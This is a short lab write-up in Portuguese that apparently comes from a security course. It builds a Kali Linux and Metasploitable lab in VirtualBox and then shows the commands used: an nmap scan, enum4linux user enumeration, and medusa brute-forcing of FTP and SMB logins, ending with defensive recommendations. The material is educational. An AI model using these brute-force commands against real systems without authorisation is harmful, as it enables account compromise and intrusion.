Criação de Ambiente
- Download da imagem pronta para utilização no Virtual  Box do Kali Lunux em https://www.kali.org/get-kali/#kali-platforms.
- Download da imagem pronta para utilização no Virtual Box do Metasploitable em https://sourceforge.net//projects/metasploitable/.
- Importação dos discos e configuração do adaptador de rede em Host-only, inicialização de ambos.

Ataques
- Identificação de vulnerabilidades via nmap
- $nmap 192.168.0.0./24
- Criado Wordlist
- Para usuários: 
- $enum4linux -a 192.168.0.107 
- e salvo em ~/usuarios.txt
- Para senhas criado ~/senhas.txt com a senha msfadmin, dentre outras.
- Atacado FTP: 
- $medusa -h 192.168.0.107 -U usuarios.txt -P senhas.txt -M ftp -t 6
Acesso:
- $ftp 192.168.0.107
- msfadmin msfadmin
- ftp>
- Atacado SMB:
- $medusa -h 192.168.0.107 -U usuarios.txt -P senhas.txt -M smbnt -t 2 -T 50
Acesso:
- smbclient -L //192.168.0.107 -U msfadmin
- msfadmin
- Mostrou os compartilhamentos.

Proteção
- Senhas fortes (8 caracteres, letra maiúscula, minúscula, número, caractere especial).
- Manter os sistemas atualizados.
- Ter antivírus nas estações.
- Efetuar trabalho de conscientização dos usuários.
